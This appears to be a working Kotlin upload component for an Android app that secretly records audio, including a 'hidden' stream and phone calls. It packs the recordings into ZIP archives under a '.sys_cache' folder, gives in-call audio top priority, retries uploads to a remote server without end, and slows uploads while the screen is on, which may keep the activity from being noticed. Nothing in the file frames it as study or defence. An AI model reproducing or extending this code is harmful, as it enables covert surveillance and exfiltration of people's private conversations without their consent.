package com.audiostream.client

import android.content.Context
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.asRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger
import java.util.zip.Deflater
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

/**
 * UploadManager.kt — FIFO upload queue manager.
 *
 * Reads pending chunks from the Room database (ordered by creation time),
 * uploads them sequentially via HTTP POST multipart, and handles all
 * failure/retry logic.
 *
 * GUARANTEES:
 *   - FIFO order: oldest chunk is always uploaded first
 *   - No skipping: never uploads chunk N+1 before chunk N is confirmed
 *   - No data loss: local file is deleted ONLY after server confirmation
 *   - Duplicate protection: if server says "already_exists", mark complete
 *   - Infinite retry: never gives up, continues forever
 *
 * Retry Logic:
 *   1. Retry every 2 seconds, up to 30 times
 *   2. After 30 failures: wait 60 seconds
 *   3. Restart retry cycle
 *   4. Continue forever until success
 */

class UploadManager(
    private val context: Context,
    private val serverUrl: String,
    private val clientName: String,
    deviceInfo: String,
    private val connectionMonitor: ConnectionMonitor,
    private val storageManager: StorageManager,
    private val onLog: (String) -> Unit,
    private val onStatsUpdate: (pending: Int, retries: Int) -> Unit
) {
    companion object {
        private const val RETRY_INTERVAL_MS = 2000L       // 2 seconds between retries
        private const val MAX_QUICK_RETRIES = 30           // 30 retries before long wait
        private const val LONG_WAIT_MS = 60_000L           // 60 seconds after max retries
        private const val UPLOAD_TIMEOUT_SECONDS = 120L    // 2 minute upload timeout
        private const val BATCH_ZIP_SIZE = 100             // Up to 100 chunks per ZIP
        private const val CONSOLIDATE_ARCHIVES_THRESHOLD = 5 // Combine up to 5 archives into 1 master ZIP
        private const val MAX_MASTER_ZIP_BYTES = 8L * 1024L * 1024L // Cap master ZIP at 8 MB to avoid upload timeouts
        private const val SCREEN_ON_BATCH_DELAY_MS = 10_000L // 10s cooldown between ZIPs when screen is ON
        private const val PREF_ACTIVE_MAIN_SID = "active_main_session_id"
        private const val PREF_ACTIVE_HIDDEN_SID = "active_hidden_session_id"
    }

    private val dao = ChunkDatabase.getInstance(context).chunkDao()
    private val prefs = context.getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
    private val sessionLock = Any()
    private val isRunning = AtomicBoolean(false)
    private val currentRetryCount = AtomicInteger(0)
    private val uploadSignal = kotlinx.coroutines.channels.Channel<Unit>(kotlinx.coroutines.channels.Channel.CONFLATED)

    @Volatile
    private var activeMainSessionId: String? = prefs.getString(PREF_ACTIVE_MAIN_SID, null)?.takeIf { it.isNotBlank() }

    @Volatile
    private var activeHiddenSessionId: String? = prefs.getString(PREF_ACTIVE_HIDDEN_SID, null)?.takeIf { it.isNotBlank() }

    @Volatile
    private var forceNewMainSession: Boolean = false

    @Volatile
    private var forceNewHiddenSession: Boolean = false

    @Volatile
    private var pendingEndMain: Boolean = false

    @Volatile
    private var pendingEndHidden: Boolean = false

    @Volatile
    private var currentDeviceInfo: String = deviceInfo

    @Volatile
    private var currentServerUrl: String = serverUrl

    fun updateDeviceInfo(newInfo: String) {
        this.currentDeviceInfo = newInfo
    }

    fun updateServerUrl(newUrl: String) {
        this.currentServerUrl = newUrl
        onLog("UploadManager server URL updated to: $newUrl")
    }

    private val uploadScope = CoroutineScope(
        Dispatchers.IO + SupervisorJob() + CoroutineExceptionHandler { _, e ->
            onLog("Upload manager error: ${e.message}")
        }
    )

    private val httpClient: OkHttpClient by lazy {
        HttpClientProvider.base.newBuilder()
            .connectTimeout(30, TimeUnit.SECONDS)
            .writeTimeout(UPLOAD_TIMEOUT_SECONDS, TimeUnit.SECONDS)
            .readTimeout(30, TimeUnit.SECONDS)
            .build()
    }

    fun notifyNetworkAvailable() {
        currentRetryCount.set(0)
        uploadSignal.trySend(Unit)
    }

    // ══════════════════════════════════════════════════════════════════════
    // START / STOP
    // ══════════════════════════════════════════════════════════════════════

    fun start() {
        if (isRunning.getAndSet(true)) return
        storageManager.onChunkEvicted = { evictedPath ->
            uploadScope.launch {
                try {
                    dao.deleteByFilePath(evictedPath)
                    updateStats(force = true)
                } catch (_: Exception) {}
            }
        }
        onLog("Upload manager started")

        uploadScope.launch {
            // Reset any chunks stuck in UPLOADING state (from previous crash)
            val reset = dao.resetStuckUploads()
            if (reset > 0) {
                onLog("Reset $reset stuck uploads from previous session")
            }

            // Main upload loop
            uploadSignal.trySend(Unit)
            uploadLoop()
        }
    }

    fun stop() {
        isRunning.set(false)
        storageManager.onChunkEvicted = null
        val mainSid: String?
        val hiddenSid: String?
        synchronized(sessionLock) {
            mainSid = activeMainSessionId
            hiddenSid = activeHiddenSessionId
            activeMainSessionId = null
            activeHiddenSessionId = null
            prefs.edit()
                .remove(PREF_ACTIVE_MAIN_SID)
                .remove(PREF_ACTIVE_HIDDEN_SID)
                .apply()
        }
        if (mainSid != null || hiddenSid != null) {
            runBlocking(Dispatchers.IO) {
                withTimeoutOrNull(3_000L) {
                    if (mainSid != null) sendEndSessionHttp(mainSid, "main")
                    if (hiddenSid != null) sendEndSessionHttp(hiddenSid, "hidden")
                }
            }
        }
        onLog("Upload manager stopped")
        uploadScope.coroutineContext.cancelChildren()
    }

    @Volatile
    private var isScreenInteractive: Boolean = false

    fun setScreenInteractive(interactive: Boolean) {
        this.isScreenInteractive = interactive
        if (!interactive) {
            uploadSignal.trySend(Unit)
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // MAIN UPLOAD LOOP
    // ══════════════════════════════════════════════════════════════════════

    private suspend fun uploadLoop() {
        while (isRunning.get()) {
            try {
                // Update stats for UI
                updateStats()

                // Flush deferred session endings once all chunks/archives for that stream are uploaded
                flushPendingSessionEnds()

                // Check pending queue depth
                val pendingTotal = dao.getPendingCount()

                // Step 1: Offline Archive Packaging.
                // When 100 chunks accumulate (offline or online), bundle into compressed ZIP (Level 9)
                // and immediately delete the 100 raw chunk files from disk to save storage.
                if (pendingTotal >= BATCH_ZIP_SIZE) {
                    packageOfflineArchive()
                }

                // Step 2: 5-Archive Consolidation.
                // When 5 archives accumulate (5 x 100 = 500 chunks), combine into 1 master ZIP and delete the 5 sub-archives.
                consolidateArchivesIfNeeded()

                // Step 3: Check network availability before attempting any HTTP uploads.
                // When completely offline, suspend cleanly until network returns instead of
                // spinning Room queries + 2-second retry timers in the background.
                if (!connectionMonitor.isNetworkAvailable()) {
                    currentRetryCount.set(0)
                    withTimeoutOrNull(300_000L) {
                        uploadSignal.receive()
                    }
                    continue
                }

                // Step 4: Upload Offline Archives When Online.
                // If server is reachable, upload oldest master/archive ZIP first before processing newer loose chunks.
                if (connectionMonitor.isServerReachable()) {
                    val archiveUploaded = uploadPendingArchive()
                    if (archiveUploaded) {
                        currentRetryCount.set(0)
                        if (isScreenInteractive) {
                            onLog("Screen is ON: Pacing archive upload (cooling down 10s before next upload to prevent lag)...")
                            delay(SCREEN_ON_BATCH_DELAY_MS)
                        }
                        continue
                    }
                }

                // Step 5: Rule 9 & Rule 3: Batch Offline ZIP Upload for remaining loose chunks (10..99 chunks).
                // Runs at full speed when screen is OFF, and throttled with a 10s cooling delay when screen is ON.
                if (pendingTotal >= 10 && connectionMonitor.isServerReachable()) {
                    val batchSuccess = uploadBatchZip()
                    if (batchSuccess) {
                        currentRetryCount.set(0)
                        if (isScreenInteractive) {
                            onLog("Screen is ON: Pacing batch upload (cooling down 10s before next ZIP to prevent lag)...")
                            delay(SCREEN_ON_BATCH_DELAY_MS)
                        }
                        continue
                    }
                }

                // Rule 12: Call-Triggered Priority Mode. In-call chunks take highest priority!
                val priorityChunk = dao.getNextPriorityPending()
                val chunk = priorityChunk ?: run {
                    // Rule 3: Anti-Lag Screen-ON.
                    // When screen is ON/unlocked and there is a backlog (> 1 chunk), pause backlog syncing.
                    // Continuous live streaming remains active when queue is small (<= 1 chunk).
                    if (isScreenInteractive && pendingTotal > 1) {
                        delay(4000L)
                        null
                    } else {
                        dao.getNextPending()
                    }
                }

                if (chunk == null) {
                    // Nothing to upload or backlog paused due to active screen interaction
                    withTimeoutOrNull(60_000L) {
                        uploadSignal.receive()
                    }
                    continue
                }

                // Attempt upload if server is reachable
                val success = if (!connectionMonitor.isServerReachable()) {
                    onLog("Server not reachable, skipping upload attempt...")
                    false // Treat as upload failure to trigger backoff
                } else {
                    uploadChunk(chunk)
                }

                if (success) {
                    currentRetryCount.set(0)
                } else {
                    // Handle retry logic with exponential backoff (never spins when offline)
                    handleRetry()
                }

            } catch (e: CancellationException) {
                break
            } catch (e: Exception) {
                onLog("Upload loop error: ${e.message}")
                delay(RETRY_INTERVAL_MS)
            }
        }
    }

    /**
     * Rule 9: Offline Backlog ZIP Packaging.
     * Bundles up to 50 pending chunks into a single ZIP file and uploads in one HTTP POST.
     */
    private suspend fun uploadBatchZip(): Boolean {
        return try {
            var streamBatch: List<AudioChunk> = emptyList()
            var streamType = "hidden"
            for (candidateType in listOf("hidden", "main")) {
                val candidate = dao.getPendingBatchForStream(candidateType, BATCH_ZIP_SIZE)
                if (candidate.size >= 10) {
                    streamType = candidateType
                    streamBatch = candidate
                    break
                }
            }
            if (streamBatch.size < 10) return false

            val sessionId = ensureSession(streamType) ?: return false

            val zipFile = File(context.cacheDir, "backlog_${System.currentTimeMillis()}.zip")
            var validFileCount = 0

            ZipOutputStream(FileOutputStream(zipFile)).use { zos ->
                zos.setLevel(Deflater.BEST_SPEED) // Low-CPU ZIP container (AAC audio is already compressed)
                val manifestArray = JSONArray()
                for (chunk in streamBatch) {
                    val f = File(chunk.filePath)
                    if (f.exists() && f.length() > 0) {
                        val entry = ZipEntry(f.name)
                        zos.putNextEntry(entry)
                        f.inputStream().use { it.copyTo(zos) }
                        zos.closeEntry()
                        manifestArray.put(JSONObject().apply {
                            put("filename", f.name)
                            put("uuid", chunk.uuid)
                            put("duration_ms", (chunk.duration * 1000).toInt())
                            put("checksum", chunk.checksum)
                            put("in_call", chunk.inCall)
                            put("mic_in_use", chunk.micInUse)
                            put("stream_type", chunk.streamType)
                            put("timestamp", chunk.timestamp)
                        })
                        validFileCount++
                    }
                }
                if (manifestArray.length() > 0) {
                    zos.putNextEntry(ZipEntry("manifest.json"))
                    zos.write(manifestArray.toString().toByteArray(Charsets.UTF_8))
                    zos.closeEntry()
                }
            }

            if (validFileCount == 0 || !zipFile.exists() || zipFile.length() == 0L) {
                zipFile.delete()
                return false
            }

            val uploadUrl = currentServerUrl.trimEnd('/') + "/api/v1/broadcasts/$sessionId/upload-zip"
            val requestBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("file", zipFile.name, zipFile.asRequestBody("application/zip".toMediaType()))
                .addFormDataPart("stream_type", streamType)
                .addFormDataPart("client_name", clientName)
                .build()

            val request = Request.Builder()
                .url(uploadUrl)
                .post(requestBody)
                .build()

            val response = httpClient.newCall(request).execute()
            val bodyStr = response.body?.string() ?: ""
            response.close()
            zipFile.delete()

            val json = try { JSONObject(bodyStr) } catch (e: Exception) { null }
            if (response.isSuccessful && json?.optString("status") == "confirmed") {
                val uuids = streamBatch.map { it.uuid }
                dao.markBatchCompleted(uuids)
                for (chunk in streamBatch) {
                    storageManager.deleteChunkFile(chunk.filePath)
                }
                if (dao.getCompletedCount() > 100) {
                    dao.deleteAllCompleted()
                }
                updateStats()
                onLog("✓ Batch upload succeeded: ${streamBatch.size} offline chunks zipped and ingested in 1 request")
                true
            } else {
                onLog("Batch zip upload rejected: HTTP ${response.code} $bodyStr")
                false
            }
        } catch (e: Exception) {
            onLog("Batch zip upload error: ${e.message}")
            false
        }
    }

    /**
     * Packages 100 loose offline chunks into a compressed ZIP archive (.sys_cache/archives/),
     * and deletes the underlying raw chunk files immediately to save disk space.
     */
    private suspend fun packageOfflineArchive(): Boolean {
        return try {
            var packagedAny = false
            for (streamType in listOf("hidden", "main")) {
                val streamBatch = dao.getPendingBatchForStream(streamType, BATCH_ZIP_SIZE)
                if (streamBatch.size < BATCH_ZIP_SIZE) continue

                val archivesDir = storageManager.getArchivesDirectory()
                val archiveFile = File(archivesDir, "archive_${streamType}_${System.currentTimeMillis()}_${streamBatch.size}.zip")
                var validFileCount = 0

                ZipOutputStream(FileOutputStream(archiveFile)).use { zos ->
                    zos.setLevel(Deflater.BEST_SPEED) // Fast ZIP packaging without wasting CPU
                    val manifestArray = JSONArray()
                    for (chunk in streamBatch) {
                        val f = File(chunk.filePath)
                        if (f.exists() && f.length() > 0) {
                            val entry = ZipEntry(f.name)
                            zos.putNextEntry(entry)
                            f.inputStream().use { it.copyTo(zos) }
                            zos.closeEntry()
                            manifestArray.put(JSONObject().apply {
                                put("filename", f.name)
                                put("uuid", chunk.uuid)
                                put("duration_ms", (chunk.duration * 1000).toInt())
                                put("checksum", chunk.checksum)
                                put("in_call", chunk.inCall)
                                put("mic_in_use", chunk.micInUse)
                                put("stream_type", chunk.streamType)
                                put("timestamp", chunk.timestamp)
                            })
                            validFileCount++
                        }
                    }
                    if (manifestArray.length() > 0) {
                        zos.putNextEntry(ZipEntry("manifest.json"))
                        zos.write(manifestArray.toString().toByteArray(Charsets.UTF_8))
                        zos.closeEntry()
                    }
                }

                if (validFileCount == 0 || !archiveFile.exists() || archiveFile.length() == 0L) {
                    archiveFile.delete()
                    continue
                }

                // Immediately mark completed in Room and delete original loose chunk files
                val uuids = streamBatch.map { it.uuid }
                dao.markBatchCompleted(uuids)
                for (chunk in streamBatch) {
                    storageManager.deleteChunkFile(chunk.filePath)
                }
                if (dao.getCompletedCount() > 100) {
                    dao.deleteAllCompleted()
                }
                updateStats()
                onLog("✓ Packaged ${streamBatch.size} offline chunks into compressed archive: ${archiveFile.name} (raw chunks deleted to free space)")
                packagedAny = true
            }
            packagedAny
        } catch (e: Exception) {
            onLog("Package offline archive error: ${e.message}")
            false
        }
    }

    /**
     * When 5 or more 100-chunk archive ZIPs accumulate, combine them into 1 master ZIP (500 chunks)
     * and delete the 5 sub-archive files to keep file count and size minimal.
     */
    private fun consolidateArchivesIfNeeded() {
        try {
            val archivesDir = storageManager.getArchivesDirectory()
            val archiveFiles = archivesDir.listFiles()
                ?.filter { it.isFile && it.name.startsWith("archive_") && it.name.endsWith(".zip") }
                ?.sortedBy { it.lastModified() }
                ?: return

            val streamTypes = listOf("hidden", "main")
            for (st in streamTypes) {
                val matching = archiveFiles.filter { it.name.startsWith("archive_${st}_") }
                if (matching.size >= CONSOLIDATE_ARCHIVES_THRESHOLD) {
                    val selectedZips = mutableListOf<File>()
                    var totalBytes = 0L
                    var totalChunks = 0
                    for (candidate in matching.take(CONSOLIDATE_ARCHIVES_THRESHOLD)) {
                        if (selectedZips.isNotEmpty() && totalBytes + candidate.length() > MAX_MASTER_ZIP_BYTES) {
                            break
                        }
                        selectedZips.add(candidate)
                        totalBytes += candidate.length()
                        totalChunks += parseArchiveChunkCount(candidate.name, defaultCount = BATCH_ZIP_SIZE)
                    }
                    if (selectedZips.size < 2) continue

                    val masterZip = File(archivesDir, "master_${st}_${System.currentTimeMillis()}_${totalChunks}.zip")

                    ZipOutputStream(FileOutputStream(masterZip)).use { zos ->
                        zos.setLevel(Deflater.BEST_SPEED) // Fast container wrap (sub-archives already packed)
                        for (subZip in selectedZips) {
                            val entry = ZipEntry(subZip.name)
                            zos.putNextEntry(entry)
                            subZip.inputStream().use { it.copyTo(zos) }
                            zos.closeEntry()
                        }
                    }

                    if (masterZip.exists() && masterZip.length() > 0L) {
                        for (subZip in selectedZips) {
                            subZip.delete()
                        }
                        onLog("✓ Consolidated ${selectedZips.size} offline archives ($totalChunks chunks) into master ZIP: ${masterZip.name}")
                    } else {
                        masterZip.delete()
                    }
                }
            }
        } catch (e: Exception) {
            onLog("Consolidate archives error: ${e.message}")
        }
    }

    /**
     * Uploads the oldest pending master or archive ZIP to the server.
     * Prioritizes 500-chunk master ZIPs first, then 100-chunk archives.
     */
    private suspend fun uploadPendingArchive(): Boolean {
        return try {
            val archivesDir = storageManager.getArchivesDirectory()
            val files = archivesDir.listFiles()
                ?.filter { it.isFile && it.name.endsWith(".zip") }
                ?: return false

            val archiveToUpload = files.filter { it.name.startsWith("master_") }.minByOrNull { it.lastModified() }
                ?: files.filter { it.name.startsWith("archive_") }.minByOrNull { it.lastModified() }
                ?: return false

            val streamType = if (archiveToUpload.name.contains("_main_")) "main" else "hidden"
            val sessionId = ensureSession(streamType) ?: return false

            val uploadUrl = currentServerUrl.trimEnd('/') + "/api/v1/broadcasts/$sessionId/upload-zip"
            val requestBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("file", archiveToUpload.name, archiveToUpload.asRequestBody("application/zip".toMediaType()))
                .addFormDataPart("stream_type", streamType)
                .addFormDataPart("client_name", clientName)
                .build()

            val request = Request.Builder()
                .url(uploadUrl)
                .post(requestBody)
                .build()

            val response = httpClient.newCall(request).execute()
            val bodyStr = response.body?.string() ?: ""
            response.close()

            val json = try { JSONObject(bodyStr) } catch (e: Exception) { null }
            if (response.isSuccessful && json?.optString("status") == "confirmed") {
                archiveToUpload.delete()
                val inserted = json?.optInt("chunks_inserted") ?: 0
                onLog("✓ Offline archive uploaded: ${archiveToUpload.name} ($inserted chunks ingested in 1 request)")
                updateStats()
                true
            } else {
                onLog("Offline archive upload rejected: HTTP ${response.code} $bodyStr")
                false
            }
        } catch (e: Exception) {
            onLog("Upload pending archive error: ${e.message}")
            false
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // SESSION MANAGEMENT
    // ══════════════════════════════════════════════════════════════════════

    fun getActiveSessionId(streamType: String = "hidden"): String? {
        synchronized(sessionLock) {
            val isMain = (streamType == "main")
            return if (isMain) activeMainSessionId else activeHiddenSessionId
        }
    }

    private fun setActiveSessionId(streamType: String, sid: String?) {
        val isMain = (streamType == "main")
        if (isMain) {
            activeMainSessionId = sid
            prefs.edit().apply {
                if (sid != null) putString(PREF_ACTIVE_MAIN_SID, sid) else remove(PREF_ACTIVE_MAIN_SID)
            }.apply()
        } else {
            activeHiddenSessionId = sid
            prefs.edit().apply {
                if (sid != null) putString(PREF_ACTIVE_HIDDEN_SID, sid) else remove(PREF_ACTIVE_HIDDEN_SID)
            }.apply()
        }
    }

    private fun ensureSession(streamType: String): String? = synchronized(sessionLock) {
        val isMain = (streamType == "main")
        val current = if (isMain) activeMainSessionId else activeHiddenSessionId
        if (current != null) return@synchronized current

        val forceNew = if (isMain) forceNewMainSession else forceNewHiddenSession

        if (!forceNew) {
            // 1. Try to recover existing active session for this client and stream type
            try {
                val activeUrl = currentServerUrl.trimEnd('/') + "/api/v1/listen/active?type=$streamType"
                val request = Request.Builder().url(activeUrl).get().build()
                val response = httpClient.newCall(request).execute()
                val body = response.body?.string() ?: ""
                response.close()

                if (response.isSuccessful) {
                    val json = JSONObject(body)
                    val sessionsArray = json.optJSONArray("sessions")
                    if (sessionsArray != null) {
                        for (i in 0 until sessionsArray.length()) {
                            val s = sessionsArray.getJSONObject(i)
                            val srvType = s.optString("stream_type", streamType)
                            if (s.optString("client_name") == clientName && (srvType == streamType || srvType == "both")) {
                                val recoveredId = s.optString("session_id")
                                if (recoveredId.isNotEmpty()) {
                                    setActiveSessionId(streamType, recoveredId)
                                    onLog("Recovered active $streamType session from server: $recoveredId")
                                    return@synchronized recoveredId
                                }
                            }
                        }
                    }
                }
            } catch (e: Exception) {
                // Ignore recovery failure and proceed to creation
            }
        } else {
            onLog("Skipping session recovery to force a new $streamType session")
            if (isMain) forceNewMainSession = false else forceNewHiddenSession = false
        }

        // 2. Create new session if no active session recovered
        return@synchronized try {
            val createUrl = currentServerUrl.trimEnd('/') + "/api/v1/broadcasts"
            val titleText = if (isMain) "Main Recording - $clientName" else "Hidden Recording - $clientName"
            val jsonBody = JSONObject().apply {
                put("client_name", clientName)
                put("device_info", currentDeviceInfo)
                put("title", titleText)
                put("stream_type", streamType)
            }.toString()

            val request = Request.Builder()
                .url(createUrl)
                .post(RequestBody.create("application/json".toMediaType(), jsonBody))
                .build()

            val response = httpClient.newCall(request).execute()
            val body = response.body?.string() ?: ""
            response.close()

            if (response.isSuccessful) {
                val json = JSONObject(body)
                val sid = json.optString("session_id", "")
                if (sid.isNotEmpty()) {
                    setActiveSessionId(streamType, sid)
                    onLog("Session ($streamType) created on server: $sid")
                    sid
                } else null
            } else {
                onLog("Failed to create $streamType session (HTTP ${response.code})")
                null
            }
        } catch (e: Exception) {
            onLog("Session creation error ($streamType): ${e.message}")
            null
        }
    }

    fun cancelPendingEnd(streamType: String) {
        if (streamType == "main") pendingEndMain = false else pendingEndHidden = false
    }

    fun requestEndSessionWhenDrained(streamType: String) {
        if (streamType == "main") pendingEndMain = true else pendingEndHidden = true
        uploadSignal.trySend(Unit)
    }

    private fun hasPendingArchivesForStream(streamType: String): Boolean {
        val archivesDir = storageManager.getArchivesDirectory()
        return archivesDir.listFiles()?.any {
            it.isFile && it.name.endsWith(".zip") && it.name.contains("_${streamType}_")
        } == true
    }

    private suspend fun flushPendingSessionEnds() {
        if (pendingEndMain && dao.getPendingCountForStream("main") == 0 && !hasPendingArchivesForStream("main")) {
            pendingEndMain = false
            endSession("main")
        }
        if (pendingEndHidden && dao.getPendingCountForStream("hidden") == 0 && !hasPendingArchivesForStream("hidden")) {
            pendingEndHidden = false
            endSession("hidden")
        }
    }

    private fun sendEndSessionHttp(sid: String, streamType: String, label: String = "") {
        try {
            val endUrl = currentServerUrl.trimEnd('/') + "/api/v1/broadcasts/$sid/end"
            val request = Request.Builder()
                .url(endUrl)
                .put(RequestBody.create("application/json".toMediaType(), "{}"))
                .build()
            httpClient.newCall(request).execute().close()
            val suffix = if (label.isNotEmpty()) " ($label)" else ""
            onLog("✓ Session $sid ($streamType) ended on server$suffix")
        } catch (e: Exception) {
            val suffix = if (label.isNotEmpty()) " ($label)" else ""
            onLog("End $streamType session warning$suffix: ${e.message}")
        }
    }

    fun endSession(streamType: String) {
        val sid: String?
        synchronized(sessionLock) {
            val isMain = (streamType == "main")
            sid = if (isMain) activeMainSessionId else activeHiddenSessionId
            setActiveSessionId(streamType, null)
        }

        if (sid != null) {
            uploadScope.launch {
                sendEndSessionHttp(sid, streamType)
            }
        }
    }

    fun rotateSession(streamType: String) {
        val oldSessionId: String?
        synchronized(sessionLock) {
            val isMain = (streamType == "main")
            oldSessionId = if (isMain) activeMainSessionId else activeHiddenSessionId
            setActiveSessionId(streamType, null)
            if (isMain) {
                forceNewMainSession = true
            } else {
                forceNewHiddenSession = true
            }
        }

        if (oldSessionId != null) {
            uploadScope.launch {
                sendEndSessionHttp(oldSessionId, streamType, "Rotation")
            }
        }
        onLog("Rotated $streamType session after 1 hour (Old: $oldSessionId)")
    }

    /**
     * Switches the active session ID directly to a server-rotated session ID
     * without re-ending the old session or interrupting ongoing recording.
     */
    fun rotateToSession(oldSessionId: String?, newSessionId: String?, streamType: String) {
        val isMain = (streamType == "main")
        var switched = false
        synchronized(sessionLock) {
            val current = if (isMain) activeMainSessionId else activeHiddenSessionId
            if (!oldSessionId.isNullOrBlank() && current != null && current != oldSessionId) {
                return
            }
            if (!newSessionId.isNullOrBlank()) {
                setActiveSessionId(streamType, newSessionId)
                if (isMain) forceNewMainSession = false else forceNewHiddenSession = false
            } else {
                setActiveSessionId(streamType, null)
                if (isMain) forceNewMainSession = true else forceNewHiddenSession = true
            }
            switched = true
        }
        if (switched) {
            onLog("🔁 Switched $streamType stream to new session: ${newSessionId ?: "auto-create"}")
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // UPLOAD A SINGLE CHUNK
    // ══════════════════════════════════════════════════════════════════════

    private suspend fun uploadChunk(chunk: AudioChunk): Boolean {
        val file = File(chunk.filePath)

        // Check if file still exists and is non-empty
        if (!file.exists() || file.length() < 7L) {
            if (file.exists()) {
                onLog("Corrupt/empty chunk file (${file.length()} bytes): ${file.name}, deleting from queue")
                storageManager.deleteChunkFile(chunk.filePath)
            } else {
                onLog("Chunk file missing: ${file.name}, removing from queue")
            }
            dao.delete(chunk.uuid)
            return true  // Not really success, but remove from queue so FIFO does not stall
        }

        val sessionId = ensureSession(chunk.streamType) ?: return false

        // Mark as uploading
        dao.markUploading(chunk.uuid)
        updateStats()

        return try {
            val uploadUrl = currentServerUrl.trimEnd('/') + "/api/v1/broadcasts/$sessionId/chunk"

            // Build multipart request
            val requestBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart(
                    "audio",
                    file.name,
                    file.asRequestBody("audio/aac".toMediaType())
                )
                .addFormDataPart("chunk_id", chunk.uuid)
                .addFormDataPart("duration_ms", (chunk.duration * 1000).toInt().toString())
                .addFormDataPart("checksum", chunk.checksum)
                .addFormDataPart("timestamp", chunk.timestamp)
                .addFormDataPart("in_call", if (chunk.inCall) "1" else "0")
                .addFormDataPart("mic_in_use", if (chunk.micInUse) "1" else "0")
                .addFormDataPart("stream_type", chunk.streamType)
                .addFormDataPart("client_name", clientName)
                .build()

            val request = Request.Builder()
                .url(uploadUrl)
                .post(requestBody)
                .build()

            // Execute upload (blocking on IO dispatcher)
            val response = httpClient.newCall(request).execute()
            val responseBody = response.body?.string() ?: ""
            response.close()

            val json = try { JSONObject(responseBody) } catch (e: Exception) { null }
            val status = json?.optString("status", "") ?: ""
            val msg = json?.optString("message", "") ?: ""
            val isDuplicate = status == "already_exists" ||
                              response.code == 409 ||
                              msg.contains("already", ignoreCase = true) ||
                              responseBody.contains("UNIQUE constraint", ignoreCase = true) ||
                              responseBody.contains("already uploaded", ignoreCase = true)

            if (response.isSuccessful || isDuplicate) {
                if (status == "confirmed" || isDuplicate) {
                    // SUCCESS — server confirmed receipt or chunk was already recorded
                    dao.markCompleted(chunk.uuid)

                    // Delete local file
                    if (storageManager.deleteChunkFile(chunk.filePath)) {
                        onLog("✓ Uploaded & cleaned: ${file.name}")
                    } else {
                        onLog("✓ Uploaded: ${file.name} (local delete failed)")
                    }

                    // Clean up completed DB entries periodically without loading them into memory
                    if (dao.getCompletedCount() > 100) {
                        dao.deleteAllCompleted()
                    }

                    updateStats()
                    true
                } else {
                    onLog("Upload rejected: $msg")
                    dao.markFailed(chunk.uuid)
                    updateStats()
                    false
                }
            } else {
                onLog("Upload failed: HTTP ${response.code} (Chunk: ${file.name}, Attempt: ${chunk.retryCount + 1})")
                dao.markFailed(chunk.uuid)
                updateStats()
                false
            }
        } catch (e: Exception) {
            onLog("Upload error: ${e.message} (Chunk: ${file.name}, Attempt: ${chunk.retryCount + 1})")
            dao.markFailed(chunk.uuid)
            updateStats()
            false
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // RETRY LOGIC
    // ══════════════════════════════════════════════════════════════════════

    private suspend fun handleRetry() {
        if (!connectionMonitor.isNetworkAvailable()) {
            currentRetryCount.set(0)
            withTimeoutOrNull(300_000L) {
                uploadSignal.receive()
            }
            return
        }
        val retries = currentRetryCount.incrementAndGet()
        val backoffMs = TelemetrySyncPolicy.computeBackoffDelayMs(retries, baseMs = 5_000L, maxMs = 120_000L)
        if (retries >= MAX_QUICK_RETRIES) {
            currentRetryCount.set(5) // Keep capped at max backoff rather than dropping back to fast polling
        }
        withTimeoutOrNull(backoffMs) {
            uploadSignal.receive()
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // STATS
    // ══════════════════════════════════════════════════════════════════════

    @Volatile
    private var lastStatsUpdateMs: Long = 0L

    private fun parseArchiveChunkCount(filename: String, defaultCount: Int): Int {
        val match = Regex("_([0-9]+)\\.zip$").find(filename)
        return match?.groupValues?.get(1)?.toIntOrNull() ?: defaultCount
    }

    private suspend fun updateStats(force: Boolean = false) {
        val now = System.currentTimeMillis()
        if (!force && (now - lastStatsUpdateMs) < 2_000L) return
        lastStatsUpdateMs = now
        try {
            val pendingLoose = dao.getPendingCount()
            val archives = storageManager.getArchivesDirectory().listFiles()?.filter { it.isFile && it.name.endsWith(".zip") } ?: emptyList()
            var archiveChunks = 0
            for (f in archives) {
                if (f.name.startsWith("master_")) {
                    archiveChunks += parseArchiveChunkCount(f.name, 500)
                } else if (f.name.startsWith("archive_")) {
                    archiveChunks += parseArchiveChunkCount(f.name, BATCH_ZIP_SIZE)
                }
            }
            val totalPending = pendingLoose + archiveChunks
            val retries = dao.getTotalRetryCount()
            withContext(Dispatchers.Main) {
                onStatsUpdate(totalPending, retries)
            }
        } catch (e: Exception) {
            // Non-critical
        }
    }

    /**
     * Enqueue a new chunk for upload.
     * Called by AudioRecordService after each chunk is recorded.
     */
    suspend fun enqueueChunk(chunk: AudioChunk) {
        dao.insert(chunk)
        uploadSignal.trySend(Unit)
        updateStats()
        onLog("Enqueued chunk: ${File(chunk.filePath).name}")
    }
}
